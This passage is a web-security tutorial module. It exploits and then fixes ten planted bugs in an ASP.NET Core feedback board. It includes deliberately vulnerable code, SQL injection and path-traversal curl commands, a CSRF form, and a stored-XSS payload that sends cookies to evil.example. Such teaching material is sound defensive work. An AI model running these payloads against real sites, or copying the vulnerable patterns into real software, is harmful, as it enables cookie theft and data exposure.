---
title: "A13: Web security essentials"
group: "Part 3: Identity and security"
summary: Review a deliberately vulnerable site, exploit ten real bugs (injection, XSS, CSRF, CORS, path traversal, open redirect and more), fix each in ASP.NET Core, and prove the fixes with tests.
decks: [web-dev, pentest-plus]
---
## What you'll learn

- How attackers use the commonest web bugs, by trying each one yourself against a site you own
- The fix for each in ASP.NET Core, and the framework features that make most of them the default
- Antiforgery tokens, `SameSite` cookies, CORS, HTTPS and HSTS, and security headers
- Secrets, password hashes and rate limits for a login
- How to write up a security review, with a test for every finding

The way to learn web security is to break things. This module gives you a small feedback board with ten security bugs, all of them common in real code. You'll exploit each one with `curl`, fix it, and write a test that would catch it coming back.

> [!PITFALL]
> Try these techniques only on code you own or have written permission to test. Running them against someone else's site is illegal in most countries, even "just to see".

## The OWASP Top 10

The **OWASP Top 10** is a list of the most serious risks to web applications, rebuilt every few years from data on real breaches. The 2025 edition:

| | Risk | In this module |
|---|---|---|
| A01 | Broken Access Control | CSRF (F3), path traversal (F5), open redirect (F6); A12's "only your own notes" |
| A02 | Security Misconfiguration | CORS (F4), missing headers (F10) |
| A03 | Software Supply Chain Failures | vulnerable packages (`dotnet list package --vulnerable`) |
| A04 | Cryptographic Failures | plain HTTP (F10) |
| A05 | Injection | SQL injection (F1), cross-site scripting (F2) |
| A06 | Insecure Design | the review itself: finding design gaps before code |
| A07 | Authentication Failures | a password in a settings file (F8), unlimited guessing (F9) |
| A08 | Software or Data Integrity Failures | trusting unsigned data or updates |
| A09 | Security Logging and Alerting Failures | logging failed logins (F9) |
| A10 | Mishandling of Exceptional Conditions | error pages that leak internals (F7) |

## The site under review

A feedback board: visitors post feedback, the admin logs in with a password, reviews entries and deletes spam, and a small JSON API serves the entries. The whole site is one file, with each bug marked `F1` to `F10`:

```csharp
// Program.cs: a feedback board with ten security bugs. Don't deploy this one.
using System.Security.Claims;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authentication.Cookies;
using Microsoft.EntityFrameworkCore;

var builder = WebApplication.CreateBuilder(args);
builder.Services.AddDbContext<AppDb>(o => o.UseSqlite(builder.Configuration.GetConnectionString("Feedback")));
builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
    .AddCookie(o =>
    {
        o.LoginPath = "/login";
        o.Cookie.SameSite = SameSiteMode.None;                                      // F3: "the cookie didn't work in an iframe"
    });
builder.Services.AddAuthorization();
builder.Services.AddCors(o => o.AddDefaultPolicy(p =>
    p.SetIsOriginAllowed(_ => true).AllowCredentials().AllowAnyHeader()));         // F4: every website, with cookies

var app = builder.Build();
app.UseDeveloperExceptionPage();                                                    // F7: stack traces for everyone
app.UseCors();
app.UseAuthentication();
app.UseAuthorization();

using (var scope = app.Services.CreateScope())
    await AppDb.ResetAsync(scope.ServiceProvider.GetRequiredService<AppDb>());

app.MapGet("/", async (AppDb db) =>
{
    var entries = await db.Entries.Where(e => e.Published).OrderBy(e => e.Id).ToListAsync();
    var items = string.Concat(entries.Select(e => $"<li><b>{e.Name}</b>: {e.Message}</li>"));   // F2: raw HTML
    return Results.Content(Page("Feedback", $"""
        <ul>{items}</ul>
        <form method="post" action="/entries">
          <input name="name" placeholder="Your name"> <input name="message" placeholder="Your feedback">
          <button>Send</button>
        </form>
        """), "text/html");
});

app.MapPost("/entries", async (HttpRequest request, AppDb db) =>
{
    var form = await request.ReadFormAsync();
    db.Entries.Add(new Entry { Name = form["name"]!, Message = form["message"]!, Published = true, CreatedAt = DateTime.UtcNow });   // F2: no review, no limits
    await db.SaveChangesAsync();
    return Results.Redirect("/");
});

app.MapGet("/search", async (string q, AppDb db) =>
    await db.Entries.FromSqlRaw($"SELECT * FROM Entries WHERE Published = 1 AND Message LIKE '%{q}%'")   // F1: SQL injection
        .Select(e => new { e.Name, e.Message }).ToListAsync());

app.MapGet("/download", (string name) =>
    Results.File(Path.Combine(AppContext.BaseDirectory, "files", name), "application/octet-stream"));   // F5: any file

app.MapGet("/login", (string? returnUrl) => Results.Content(Page("Log in", $"""
    <form method="post" action="/login?returnUrl={returnUrl}">
      <input name="password" type="password" placeholder="Admin password"> <button>Log in</button>
    </form>
    """), "text/html"));

app.MapPost("/login", async (HttpContext http, string? returnUrl, IConfiguration config) =>
{
    var form = await http.Request.ReadFormAsync();
    if (form["password"] != config["Admin:Password"])                               // F8: a password in appsettings.json; F9: guess forever
        return Results.Unauthorized();
    var admin = new ClaimsPrincipal(new ClaimsIdentity([new Claim(ClaimTypes.Name, "admin")], CookieAuthenticationDefaults.AuthenticationScheme));
    await http.SignInAsync(admin);
    return Results.Redirect(returnUrl ?? "/admin");                                // F6: redirects anywhere
});

app.MapGet("/admin", async (AppDb db) => Results.Content(Page("Admin",
    string.Concat((await db.Entries.ToListAsync()).Select(e => $"<p>#{e.Id} {e.Name}: {e.Message} <form method=\"post\" action=\"/admin/delete/{e.Id}\"><button>Delete</button></form></p>"))), "text/html"))
    .RequireAuthorization();

app.MapPost("/admin/delete/{id:int}", async (int id, AppDb db) =>                // F3: no antiforgery token
{
    await db.Entries.Where(e => e.Id == id).ExecuteDeleteAsync();
    return Results.Redirect("/admin");
}).RequireAuthorization();

app.MapGet("/api/me", (ClaimsPrincipal user) => new { name = user.Identity?.Name, entriesToReview = 1 }).RequireAuthorization();

app.Run();                                                                          // F10: no HTTPS, no security headers

static string Page(string title, string body) =>
    $"<!doctype html><html><head><meta charset=\"utf-8\"><title>{title}</title></head><body><h1>{title}</h1>{body}</body></html>";
```

```json
{
  "ConnectionStrings": { "Feedback": "Data Source=feedback.db" },
  "Admin": { "Password": "letmein2026" },
  "Logging": { "LogLevel": { "Default": "Information", "Microsoft.AspNetCore": "Warning", "Microsoft.EntityFrameworkCore": "Warning" } },
  "AllowedHosts": "*"
}
```

`Data.cs` holds the `Entry` class and seeds three entries; the third is private, waiting for review. It's the same in both versions, and shown in the project solution.

Each section below runs the attack against this site (on `http://localhost:5200`), then shows the fix from the hardened version (on `https://localhost:5201`).

## Injection (F1)

The search builds its SQL by pasting the query string into it. Type SQL instead of a search term, and it becomes part of the query:

```text
# F1: SQL injection. A normal search, then one that rewrites the query:
$ curl -s -G http://localhost:5200/search --data-urlencode "q=coffee"
[{"name":"Ada","message":"Lovely café, great coffee."}]
$ curl -s -G http://localhost:5200/search --data-urlencode "q=' OR 1=1 --"
[{"name":"Ada","message":"Lovely café, great coffee."},{"name":"Grace","message":"The wifi password on the wall is out of date."},{"name":"Linus","message":"Please refund order 4411 to card ending 0119, and call me on 555-0100."}]
```

`' OR 1=1 --` closes the string, adds a condition that's always true, and comments out the rest, so the query returns every entry, including Linus's private one with his phone number. A more patient attacker uses `UNION SELECT` to read any table in the database.

The compiler saw it coming. EF Core's analyzer warns about exactly this:

```text
Program.cs(50,22): warning EF1002: Method 'FromSqlRaw' inserts interpolated strings directly into the SQL, without any protection against SQL injection.
```

The fix is to never build SQL from strings. A LINQ query is the simplest, because EF Core sends every value as a **parameter**, separately from the SQL, so it can only ever be data:

```csharp
// excerpt: Program.cs
await db.Entries.Where(e => e.Published && e.Message.Contains(q))    // F1: LINQ sends q as a parameter
```

```text
# F1: the injection is now just text to search for:
$ curl -sk -G https://localhost:5201/search --data-urlencode "q=coffee"
[{"name":"Ada","message":"Lovely café, great coffee."}]
$ curl -sk -G https://localhost:5201/search --data-urlencode "q=' OR 1=1 --"
[]
```

When you do need SQL, use `FromSql` with an interpolated string: despite looking like the vulnerable code, it turns each `{value}` into a parameter (practice 1). `FromSqlRaw` and `ExecuteSqlRaw` are for SQL with no outside values at all.

## Cross-site scripting (F2)

The home page builds HTML by pasting in names and messages. Post a name that *is* HTML, and it becomes part of the page:

```text
# F2: a script, posted as a name, goes straight onto the page for every visitor:
$ curl -s -o /dev/null -w "%{http_code}\n" http://localhost:5200/entries --data-urlencode "name=<script>new Image().src='https://evil.example/?c='+document.cookie</script>" --data-urlencode "message=Great!"
302
$ curl -s http://localhost:5200/ | grep -o "<li><b><script>.*</script>"
<li><b><script>new Image().src='https://evil.example/?c='+document.cookie</script>
```

Every visitor's browser now runs that script, which sends their cookies to the attacker. That's **stored cross-site scripting (XSS)**: the attacker's code runs inside your site, with everything your site can do.

The fix is **encoding**: turn `<`, `>`, `&` and quotes into `&lt;`, `&gt;`, `&amp;` and `&quot;`, so text always shows as text:

```csharp
// excerpt: Program.cs
var items = string.Concat(entries.Select(e => $"<li><b>{Html.Encode(e.Name)}</b>: {Html.Encode(e.Message)}</li>"));   // F2
```

`Html.Encode` is one line, calling `HtmlEncoder.Default.Encode`. You rarely need it: Razor Pages (A14), MVC and Blazor encode everything they write by default, and you have to go out of your way (`@Html.Raw`, `MarkupString`) to write raw HTML. Building HTML in strings, as this site does, is where XSS lives.

Three more layers make a slip less likely and less harmful: new entries wait for review instead of going live, names and messages have length limits, and a **Content Security Policy** (F10) tells browsers not to run inline scripts at all, so even an unencoded `<script>` does nothing.

```text
# F2 and F6: with a token (a real visitor's browser has one), the entry is saved, waits for review, and is encoded on the admin page:
$ TOKEN=$(curl -sk -c jar.txt https://localhost:5201/ | grep -o 'name="__RequestVerificationToken" value="[^"]*"' | cut -d'"' -f4); curl -sk -o /dev/null -w "%{http_code}\n" -b jar.txt https://localhost:5201/entries --data-urlencode "name=<script>alert(1)</script>" --data-urlencode "message=Great!" --data-urlencode "__RequestVerificationToken=$TOKEN"
302
$ curl -sk https://localhost:5201/ | grep -c "alert"
0
$ TOKEN=$(curl -sk -c jar.txt -b jar.txt https://localhost:5201/login | grep -o 'name="__RequestVerificationToken" value="[^"]*"' | cut -d'"' -f4); curl -sk -i -c jar.txt -b jar.txt "https://localhost:5201/login?returnUrl=https://evil.example/login" --data-urlencode "password=a long admin passphrase" --data-urlencode "__RequestVerificationToken=$TOKEN" | grep -i -e "^HTTP" -e "^location" -e "^set-cookie: .aspnetcore.cookies" | sed -E 's/(Cookies=.{12})[^;]*/\1.../'
HTTP/2 302
location: /admin
set-cookie: .AspNetCore.Cookies=CfDJ8N0Wzllv...; path=/; secure; samesite=strict; httponly
$ curl -sk -b jar.txt https://localhost:5201/admin | grep -o "#4 .*(waiting)"
#4 &lt;script&gt;alert(1)&lt;/script&gt;: Great! (waiting)
```

## Cross-site request forgery (F3)

The admin's cookie is sent with every request to the site, including requests that *other* sites make the browser send. An attacker's page can hold a form that posts to your site and submits itself:

```html
<!-- On https://evil.example: the admin visits, and entry 1 is deleted -->
<form method="post" action="http://localhost:5200/admin/delete/1"></form>
<script>document.forms[0].submit()</script>
```

That's **cross-site request forgery (CSRF)**. The site can't tell it from a real click: the request carries the admin's cookie, and the cookie is all the site checks:

```text
# F3: a delete with the cookie and nothing else is accepted, so a form on any site can do it:
$ curl -s -i -b cookies.txt -X POST http://localhost:5200/admin/delete/1 | grep -i -e "^HTTP" -e "^location"
HTTP/1.1 302 Found
Location: /admin
```

Two defences, and the hardened site uses both:

- **`SameSite` cookies.** `SameSite=Strict` tells the browser not to send the cookie on requests that start on another site; `Lax` (ASP.NET Core's default) still sends it on top-level links but not on cross-site posts. The vulnerable site set `SameSite=None`, which turns this protection off, usually to make something else work.
- **Antiforgery tokens.** Each form carries a hidden, random token tied to the visitor's session, and the server refuses a form without the right one. Another site can make the browser *send* a form, but it can't *read* your page to copy the token.

```csharp
// excerpt: Program.cs
builder.Services.AddAntiforgery(o => o.Cookie.SecurePolicy = CookieSecurePolicy.Always);   // F3: a token in every form
// ...
app.UseAntiforgery();
```

`UseAntiforgery()` checks the token on every endpoint that reads a form (`[FromForm]` parameters, `IFormCollection`, `IFormFile`), and the pages put the token in each form with `IAntiforgery.GetAndStoreTokens`:

```text
# F3: a form without the antiforgery token is refused:
$ curl -sk -o /dev/null -w "%{http_code}\n" https://localhost:5201/entries --data-urlencode "name=<script>alert(1)</script>" --data-urlencode "message=Great!"
400
```

> [!PITFALL]
> The token is checked when the endpoint *reads the form*. `POST /admin/delete/{id}` needs no form fields, so at first it read none, and a test showed that a forged delete still worked. The fix takes an `IFormCollection` parameter it doesn't otherwise use, with a comment saying why. Razor Pages checks every POST for you; MVC controllers need `[AutoValidateAntiforgeryToken]` (or the global filter of the same name); Blazor's forms add and check the token for you.

APIs that use tokens in the `Authorization` header (A11, A12) don't need any of this: browsers never add that header by themselves, so there's nothing to forge.

## CORS (F4)

Browsers stop a page on one site from reading responses from another: the **same-origin policy**. **CORS** (cross-origin resource sharing) is how a server relaxes that for sites it trusts. The vulnerable site trusts every site, and with cookies:

```csharp
// excerpt: the vulnerable Program.cs
p.SetIsOriginAllowed(_ => true).AllowCredentials().AllowAnyHeader()
```

```text
# F4: any website may read the admin's data with the admin's cookie:
$ curl -s -i -b cookies.txt -H "Origin: https://evil.example" http://localhost:5200/api/me | grep -i -e "^HTTP" -e "^access-control" -e "^{"
HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: https://evil.example
{"name":"admin","entriesToReview":1}
```

Any page the admin visits can now read `/api/me`, and anything else, as the admin. (ASP.NET Core refuses `AllowAnyOrigin()` together with `AllowCredentials()`; `SetIsOriginAllowed(_ => true)` gets around that check, which is why it turns up in code.)

The fix is to allow as little as possible. The private endpoints get no CORS at all; the one public list is open to the partner sites named in configuration, for `GET`, without cookies:

```csharp
// excerpt: Program.cs
builder.Services.AddCors(o => o.AddPolicy("partners", p =>                         // F4: named sites only, no cookies
    p.WithOrigins(builder.Configuration.GetSection("Cors:Origins").Get<string[]>() ?? []).WithMethods("GET")));
// ...
.RequireCors("partners");                                                       // F4: public data, for named partner sites
```

```text
# F4: no CORS headers for other sites, so their pages can't read the answer:
$ curl -sk -i -b jar.txt -H "Origin: https://evil.example" https://localhost:5201/api/me | grep -i -e "^HTTP" -e "^access-control" -e "^{"
HTTP/2 200
{"name":"admin","entriesToReview":1}
$ curl -sk -i -H "Origin: https://partner.example" https://localhost:5201/api/entries | grep -i -e "^HTTP" -e "^access-control"
HTTP/2 200
access-control-allow-origin: https://partner.example
```

The first response still arrives, because CORS is enforced by the *browser*: without an `Access-Control-Allow-Origin` header, the browser hides the answer from the other site's script. That's also why CORS is no substitute for authentication: `curl` ignores it.

## Paths and redirects (F5, F6)

The download endpoint joins a folder and a name, and trusts the name:

```text
# F5 and F8: a path with ".." walks out of the files folder, to the settings and the admin password:
$ curl -s "http://localhost:5200/download?name=menu.txt"
Opening hours: 8 to 6, every day.
$ curl -s "http://localhost:5200/download?name=../appsettings.json"
{
  "ConnectionStrings": { "Feedback": "Data Source=feedback.db" },
  "Admin": { "Password": "letmein2026" },
  "Logging": { "LogLevel": { "Default": "Information", "Microsoft.AspNetCore": "Warning", "Microsoft.EntityFrameworkCore": "Warning" } },
  "AllowedHosts": "*"
}
```

`../` climbs out of `files/`, and the settings file, with the admin password, is one request away. That's **path traversal**. `Path.Combine` doesn't help: given an absolute path such as `/etc/passwd` as its second argument, it returns that path unchanged. The fix resolves the full path first, then checks it's still inside the folder:

```csharp
// excerpt: Program.cs
string folder = Path.Combine(AppContext.BaseDirectory, "files");
string path = Path.GetFullPath(Path.Combine(folder, name));                    // F5: resolve "..", then check where it went
if (!path.StartsWith(folder + Path.DirectorySeparatorChar, StringComparison.Ordinal) || !File.Exists(path))
    return Results.NotFound();
```

The login has a similar trust problem with `returnUrl`:

```text
# F6: log in through a link from an attacker, and land on their site:
$ curl -s -i -c cookies.txt "http://localhost:5200/login?returnUrl=https://evil.example/login" -d "password=letmein2026" | grep -i -e "^HTTP" -e "^location" -e "^set-cookie" | sed -E 's/(Cookies=.{12})[^;]*/\1.../'
HTTP/1.1 302 Found
Location: https://evil.example/login
Set-Cookie: .AspNetCore.Cookies=CfDJ8N0Wzllv...; path=/; samesite=none; httponly
```

An attacker sends the admin a link to the real login page, the admin logs in for real, and lands on the attacker's look-alike page saying "wrong password, try again". That's an **open redirect**. The fix redirects only to paths on this site:

```csharp
// Html.cs
using System.Text.Encodings.Web;
using Microsoft.AspNetCore.Antiforgery;

public static class Html
{
    /// <summary>Text into HTML: &lt; &gt; &amp; and quotes become entities, so text can never become markup (F2).</summary>
    public static string Encode(string text) => HtmlEncoder.Default.Encode(text);

    public static IResult Page(string title, string body) => Results.Content(
        $"<!doctype html><html><head><meta charset=\"utf-8\"><title>{Encode(title)}</title></head><body><h1>{Encode(title)}</h1>{body}</body></html>",
        "text/html; charset=utf-8");

    /// <summary>The hidden form field UseAntiforgery checks (F3). Razor Pages and Blazor forms add it for you.</summary>
    public static string AntiforgeryField(HttpContext http, IAntiforgery antiforgery)
    {
        var tokens = antiforgery.GetAndStoreTokens(http);
        return $"<input type=\"hidden\" name=\"{tokens.FormFieldName}\" value=\"{Encode(tokens.RequestToken!)}\">";
    }

    /// <summary>A path on this site ("/admin"), not another site ("https://evil.example", "//evil.example", "/\evil.example") (F6).</summary>
    public static bool IsLocalUrl(string? url) =>
        !string.IsNullOrEmpty(url) && url[0] == '/' && (url.Length == 1 || (url[1] != '/' && url[1] != '\\'));
}
```

`//evil.example` and `/\evil.example` start with `/` but browsers treat them as other sites, so `IsLocalUrl` refuses them too. MVC and Razor Pages have the same check built in, as `Url.IsLocalUrl` and `LocalRedirect`.

## Errors (F7)

`UseDeveloperExceptionPage()` is a great tool on your own machine and a gift to an attacker anywhere else:

```text
# F7: one quote breaks the SQL, and the error page shows the error and where the code is:
$ curl -s -G http://localhost:5200/search --data-urlencode "q='" | grep -o -e "SQLite Error 1: [^<]*" -e "Feedback.Vulnerable/Program.cs:line [0-9]*" | sort -u
Feedback.Vulnerable/Program.cs:line 50
SQLite Error 1: 'unrecognized token: "'
```

The error confirms the SQL injection, and the page around it shows source file paths, line numbers and the stack. `WebApplication` already shows that page only in Development, so the vulnerable site went out of its way to add it. The hardened site shows problem details instead, and keeps the details in its log:

```text
# F7: a bad request gets a short problem, with no internals:
$ curl -sk https://localhost:5201/search
{"type":"https://tools.ietf.org/html/rfc9110#section-15.5.1","title":"Bad Request","status":400,"traceId":"00-107ea16da29283da8b7f58c81fe48c30-b772d6f327631ed3-00"}
```

## Secrets and passwords (F8, F9)

The admin password was in `appsettings.json`: in Git, in every copy of the code, in plain text, and (thanks to F5) downloadable. The hardened site keeps only a **hash** of it, made with Identity's `PasswordHasher` (PBKDF2, salted and slow, as in A11), and reads it from configuration that isn't in the repository:

```bash
dotnet user-secrets init
dotnet run -- hash-password
dotnet user-secrets set "Admin:PasswordHash" "AQAAAAIAAYagAAAAEEzZ...the hash it printed..."
```

User secrets apply only in Development. In production, the same setting comes from an environment variable (`Admin__PasswordHash`) or a secret store such as Azure Key Vault.

Login attempts are now limited with ASP.NET Core's rate limiter, 5 a minute per address, and each failure is logged:

```csharp
// excerpt: Program.cs
builder.Services.AddRateLimiter(o =>                                                // F9: 5 login attempts a minute per address
{
    o.RejectionStatusCode = StatusCodes.Status429TooManyRequests;
    o.AddPolicy("login", http => RateLimitPartition.GetFixedWindowLimiter(
        http.Connection.RemoteIpAddress?.ToString() ?? "unknown",
        _ => new FixedWindowRateLimiterOptions { PermitLimit = 5, Window = TimeSpan.FromMinutes(1) }));
});
// ...
}).RequireRateLimiting("login");
```

```text
# F9: five tries a minute; the admin's login above was the first, so the fifth guess is refused:
$ TOKEN=$(curl -sk -c guess.txt https://localhost:5201/login | grep -o 'name="__RequestVerificationToken" value="[^"]*"' | cut -d'"' -f4); for i in $(seq 6); do curl -sk -o /dev/null -w "%{http_code} " -b guess.txt https://localhost:5201/login --data-urlencode "password=guess$i" --data-urlencode "__RequestVerificationToken=$TOKEN"; done; echo
401 401 401 401 429 429
```

> [!NOTE]
> Behind a reverse proxy or load balancer, every request arrives from the proxy's address, so a limit per address would be one limit for everyone. Configure the forwarded headers middleware (`UseForwardedHeaders`, with the proxy listed as trusted) so `RemoteIpAddress` is the real client's.

## HTTPS, HSTS and security headers (F10)

Over plain HTTP, anyone on the network path (the café's wifi, for a start) can read and change everything, including the admin's cookie. The hardened site redirects HTTP to HTTPS, marks its cookies `Secure` so they're never sent over HTTP, and sends **HSTS** (`Strict-Transport-Security`), which tells browsers to use HTTPS for this site from then on, without trying HTTP first:

```csharp
// excerpt: Program.cs
if (!app.Environment.IsDevelopment())
{
    app.UseExceptionHandler();                                                      // F7: problem details, no stack trace
    app.UseHsts();                                                                  // F10: browsers remember to use HTTPS
}
app.UseStatusCodePages();
app.UseHttpsRedirection();                                                          // F10
app.UseSecurityHeaders();                                                           // F10, and F2's second line of defence
```

`UseHsts` never sends the header to `localhost` (a browser that remembered HTTPS-only for `localhost` would break every other app you run there), so the test checks it on a real-looking host name.

The other headers come from a small middleware:

```csharp
// SecurityHeaders.cs (F10)
public static class SecurityHeaders
{
    public static IApplicationBuilder UseSecurityHeaders(this IApplicationBuilder app) => app.Use(async (http, next) =>
    {
        http.Response.OnStarting(() =>
        {
            var h = http.Response.Headers;
            // Only this site's own scripts, styles and images; no inline script, no framing, no plugins.
            h.ContentSecurityPolicy = "default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'";
            h.XContentTypeOptions = "nosniff";                // don't guess a file is HTML
            h["Referrer-Policy"] = "strict-origin-when-cross-origin";
            h["Permissions-Policy"] = "camera=(), microphone=(), geolocation=()";
            return Task.CompletedTask;
        });
        await next(http);
    });
}
```

```text
# F10: HTTP redirects to HTTPS, and every answer carries the headers:
$ curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" http://localhost:5200/
307 https://localhost:5201/
$ curl -sk -D - -o /dev/null https://localhost:5201/ | grep -iv -e "^date" -e "^set-cookie" -e "^content-length"
HTTP/2 200
content-type: text/html; charset=utf-8
server: Kestrel
cache-control: no-cache, no-store
pragma: no-cache
x-frame-options: SAMEORIGIN
content-security-policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'
x-content-type-options: nosniff
referrer-policy: strict-origin-when-cross-origin
permissions-policy: camera=(), microphone=(), geolocation=()
```

`X-Frame-Options: SAMEORIGIN` and the `no-cache` headers weren't added by this code: antiforgery adds them to every page that holds a token, so that page can't be framed or cached by another site.

## Practice

**1. SQL you write yourself.** Fix F1 but keep the SQL: rewrite the search with `FromSql`, and check that `' OR 1=1 --` finds nothing.

:::hint
`FromSql` takes an interpolated string (`$"..."`) and sends each `{value}` as a parameter. The `%` signs can't go inside the parameter's quotes any more; in SQLite, join them with `||`.
:::

:::solution
```csharp
// excerpt: Program.cs
app.MapGet("/search", async (string q, AppDb db) =>
    await db.Entries.FromSql($"SELECT * FROM Entries WHERE Published = 1 AND Message LIKE '%' || {q} || '%'")
        .Select(e => new { e.Name, e.Message }).ToListAsync());
```

The build no longer warns, `coffee` still finds Ada's entry, and `' OR 1=1 --` returns `[]`: the whole string is one parameter, compared with `LIKE`.
:::

**2. Encoding or CSP?** The hardened site encodes all text *and* sends a Content Security Policy that blocks inline scripts. If you had to pick one, which, and why not rely on the other alone?

:::answer
Encoding, because it fixes the bug: text can't become markup, in any browser. CSP is a second line of defence: it limits the damage when encoding is missed somewhere, but older browsers or a loosened policy (`'unsafe-inline'`, an allowed CDN that hosts attacker files) can let scripts through, and HTML injection without scripts (fake forms, misleading links) still works. Use both.
:::

**3. Review this code.** Each line below came from a real code review. Name the bug and the fix.

```csharp
// excerpt: three endpoints
app.MapGet("/go", (string next) => Results.Redirect(next));
app.MapGet("/avatar/{file}", (string file) => Results.File(Path.Combine("/srv/avatars", file)));
app.MapGet("/users", (string sort, AppDb db) => db.Users.FromSqlRaw($"SELECT * FROM Users ORDER BY {sort}"));
```

:::answer
1. An open redirect (F6): only redirect to local paths (`IsLocalUrl`, or `LocalRedirect` in MVC), or look `next` up in a list of allowed places.
2. Path traversal (F5): resolve with `Path.GetFullPath` and check the result is inside `/srv/avatars`, or better, store avatars under generated names and look them up by user id.
3. SQL injection (F1). Column names can't be parameters, so `FromSql` doesn't help here: map the input to a fixed list (`sort switch { "name" => q.OrderBy(u => u.Name), "joined" => q.OrderBy(u => u.Joined), _ => q.OrderBy(u => u.Id) }`) and use LINQ.
:::

## Project: Security review

> [!PROJECT]
> Review and fix `Feedback.Vulnerable`:
> 1. For each finding, run the attack and save what you see.
> 2. Write `SECURITY-REVIEW.md`: a table of findings with severity, the OWASP category and the fix, and a list of what you didn't fix and why.
> 3. Build the fixed `Feedback` project.
> 4. Write tests against the fixed site, at least one per finding, named after it, so a failing test says which bug came back.
> 5. Run the same attacks against the fixed site.

:::hint
Test against the site as production runs it: `UseEnvironment("Production")` in the factory, an `https://` base address with a real-looking host name, and `https_port` set, so HTTPS redirection, HSTS and the exception handler all behave as they will for real.
:::

:::hint
A test of a form needs the token, just as a browser does: load the page, take the `__RequestVerificationToken` field's value out of the HTML, and post it back with the same client (`WebApplicationFactory`'s client keeps cookies).
:::

:::solution Project solution
The review:

```markdown
# Security review: Feedback board

Reviewed: `Feedback.Vulnerable`. Fixed in: `Feedback`. Each finding has tests in `Feedback.Tests/SecurityTests.cs` named after it.

| ID | Finding | Severity | OWASP Top 10:2025 | Fix |
|---|---|---|---|---|
| F1 | Search builds SQL from the query string: `' OR 1=1 --` lists unpublished entries | High | A05 Injection | LINQ query; EF sends `q` as a parameter. Length limit. |
| F2 | Names and messages go into the page as raw HTML: stored XSS | High | A05 Injection | Encode all text with `HtmlEncoder`; new entries wait for review; length limits; CSP without inline script. |
| F3 | Admin forms have no antiforgery token, and the cookie is `SameSite=None`: any site can make the admin delete entries | High | A01 Broken Access Control | Antiforgery tokens in every form (`UseAntiforgery`); cookie `SameSite=Strict`. |
| F4 | CORS allows every origin with credentials: any site can read `/api/me` as the admin | High | A02 Security Misconfiguration | No CORS on private endpoints; public data allowed only for configured origins, without credentials. |
| F5 | `/download?name=../appsettings.json` reads any file the app can | Critical | A01 Broken Access Control | Resolve the full path and require it inside `files/`. |
| F6 | `returnUrl` after login can be another site: phishing after a real login | Medium | A01 Broken Access Control | Redirect only to local paths, else `/admin`. |
| F7 | The developer exception page runs in production: SQL errors, file paths and line numbers | Medium | A10 Mishandling of Exceptional Conditions | Developer page only in Development; `UseExceptionHandler` and problem details elsewhere. |
| F8 | The admin password is in `appsettings.json`, in plain text, in Git | High | A07 Authentication Failures | A PBKDF2 hash (`PasswordHasher`) from user secrets or an environment variable. |
| F9 | Unlimited login attempts | Medium | A07 Authentication Failures | 5 attempts a minute per address (rate limiter); failures logged. |
| F10 | Plain HTTP, cookies without `Secure`, no security headers | Medium | A04 Cryptographic Failures, A02 | HTTPS redirection, HSTS, `Secure` cookies, CSP, `nosniff`, `Referrer-Policy`, `Permissions-Policy`. |

## Not fixed here

- The admin is one shared password. A real site would use accounts (A11), with two-factor authentication for admins.
- Data protection keys (they encrypt the cookies and tokens) are kept in the default place, which suits one server. With several servers or containers, persist them in shared storage (`AddDataProtection().PersistKeysTo...`).
- Dependencies: check with `dotnet list package --vulnerable --include-transitive` in CI (A03 Software Supply Chain Failures).
```

The fixed site. `Data.cs` is the same in both:

```csharp
// Data.cs
using Microsoft.EntityFrameworkCore;

public sealed class Entry
{
    public int Id { get; set; }
    public required string Name { get; set; }
    public required string Message { get; set; }
    public bool Published { get; set; }                       // new entries wait for the admin to publish them
    public DateTime CreatedAt { get; set; }
}

public sealed class AppDb(DbContextOptions<AppDb> options) : DbContext(options)
{
    public DbSet<Entry> Entries => Set<Entry>();

    /// <summary>A fresh database with a few entries, one of them private. EnsureCreated keeps this module about security, not migrations.</summary>
    public static async Task ResetAsync(AppDb db)
    {
        await db.Database.EnsureDeletedAsync();
        await db.Database.EnsureCreatedAsync();
        var at = new DateTime(2026, 12, 1, 9, 0, 0, DateTimeKind.Utc);
        db.Entries.AddRange(
            new Entry { Name = "Ada", Message = "Lovely café, great coffee.", Published = true, CreatedAt = at },
            new Entry { Name = "Grace", Message = "The wifi password on the wall is out of date.", Published = true, CreatedAt = at.AddDays(1) },
            new Entry { Name = "Linus", Message = "Please refund order 4411 to card ending 0119, and call me on 555-0100.", Published = false, CreatedAt = at.AddDays(2) });
        await db.SaveChangesAsync();
    }
}
```

```csharp
// Program.cs: the same feedback board, after the security review. Each fix is marked with its finding.
using System.Security.Claims;
using System.Threading.RateLimiting;
using Microsoft.AspNetCore.Antiforgery;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authentication.Cookies;
using Microsoft.AspNetCore.Identity;
using Microsoft.AspNetCore.Mvc;
using Microsoft.EntityFrameworkCore;

// F8: make the admin password's hash for user secrets: dotnet run -- hash-password
if (args is ["hash-password"])
{
    Console.Write("Password: ");
    Console.WriteLine(new PasswordHasher<string>().HashPassword("admin", Console.ReadLine() ?? ""));
    return;
}

var builder = WebApplication.CreateBuilder(args);
builder.Services.AddDbContext<AppDb>(o => o.UseSqlite(builder.Configuration.GetConnectionString("Feedback")));
builder.Services.AddProblemDetails();
builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
    .AddCookie(o =>
    {
        o.LoginPath = "/login";
        o.Cookie.SameSite = SameSiteMode.Strict;                                    // F3: never sent from other sites
        o.Cookie.SecurePolicy = CookieSecurePolicy.Always;                          // F10: HTTPS only
        o.ExpireTimeSpan = TimeSpan.FromHours(1);
    });
builder.Services.AddAuthorization();
builder.Services.AddAntiforgery(o => o.Cookie.SecurePolicy = CookieSecurePolicy.Always);   // F3: a token in every form
builder.Services.AddCors(o => o.AddPolicy("partners", p =>                         // F4: named sites only, no cookies
    p.WithOrigins(builder.Configuration.GetSection("Cors:Origins").Get<string[]>() ?? []).WithMethods("GET")));
builder.Services.AddRateLimiter(o =>                                                // F9: 5 login attempts a minute per address
{
    o.RejectionStatusCode = StatusCodes.Status429TooManyRequests;
    o.AddPolicy("login", http => RateLimitPartition.GetFixedWindowLimiter(
